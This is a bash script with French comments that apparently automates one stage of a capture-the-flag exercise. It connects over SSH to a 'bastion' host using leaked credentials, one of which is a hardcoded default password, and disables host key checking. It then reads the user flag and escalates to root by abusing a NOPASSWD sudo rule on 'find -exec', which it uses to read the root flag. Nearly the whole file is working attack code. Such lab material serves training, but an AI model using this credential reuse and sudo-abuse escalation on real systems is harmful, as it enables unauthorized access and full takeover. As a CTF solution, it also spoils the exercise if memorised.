#!/usr/bin/env bash
# Etape 4 : acces au bastion et elevation de privileges.
# a) connexion SSH avec les identifiants fuites -> flag 2
# b) privesc via "sudo find" (regle NOPASSWD) -> flag 3
set -uo pipefail
cd "$(dirname "$0")"
. ./lib.sh

# Valeurs par defaut si le script est lance seul.
DEPLOY_USER="${DEPLOY_USER:-deploy}"
DEPLOY_PASS="${DEPLOY_PASS:-S3rv1ceD3ploy2026}"

SSH_OPTS="-o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR"

titre "Connexion SSH au bastion $BASTION (compte $DEPLOY_USER)"

# flag 2 : fichier dans le home de l'utilisateur de service.
info "Lecture du flag utilisateur"
FLAG2="$(sshpass -p "$DEPLOY_PASS" ssh $SSH_OPTS "$DEPLOY_USER@$BASTION" 'cat ~/flag.txt' 2>/dev/null)"
[ -n "$FLAG2" ] && flag "Flag 2 (bastion user) : $FLAG2"

titre "Elevation de privileges via sudo find (NOPASSWD)"

# find peut executer une commande en tant que root (-exec) sans mot de passe.
info "Lecture du flag root via sudo find -exec"
FLAG3="$(sshpass -p "$DEPLOY_PASS" ssh $SSH_OPTS "$DEPLOY_USER@$BASTION" \
  'sudo find /root -maxdepth 1 -name flag -exec cat {} \;' 2>/dev/null)"
[ -n "$FLAG3" ] && flag "Flag 3 (root) : $FLAG3"

echo ""
ok "Chaine complete : les trois flags ont ete recuperes."
